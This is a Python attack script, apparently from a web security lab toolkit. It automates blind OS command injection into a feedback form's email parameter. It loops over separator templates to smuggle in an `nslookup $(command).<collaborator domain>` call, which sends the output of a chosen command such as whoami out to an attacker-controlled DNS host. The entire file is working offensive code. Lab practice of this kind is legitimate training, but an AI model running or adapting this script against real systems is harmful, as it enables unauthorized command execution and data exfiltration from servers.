#!/usr/bin/env python3
import argparse

from ..client import base_parser
from . import vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("oob", help="Burp Collaborator domain")
    ap.add_argument("--path", default="/feedback/submit")
    ap.add_argument("--param", default="email")
    ap.add_argument("--base", default="x")
    ap.add_argument("--body", default="csrf=CSRF&name=x&email=x&subject=x&message=x")
    ap.add_argument("--data", help="command whose output is exfiltrated as a subdomain, e.g. whoami")
    args = ap.parse_args()
    cmd = f"nslookup $({args.data}).{args.oob}" if args.data else f"nslookup {args.oob}"
    for template in vectors.SEPARATORS:
        value = vectors.inject(args.base, template, cmd)
        resp = vectors.send(args.url, args.path, args.param, value, body=args.body, session=args.session)
        print(f"fired via {template!r}  [{resp.status_code}]  ->  {value!r}")
    print(f"\npoll {args.oob} for DNS interactions")


if __name__ == "__main__":
    main()
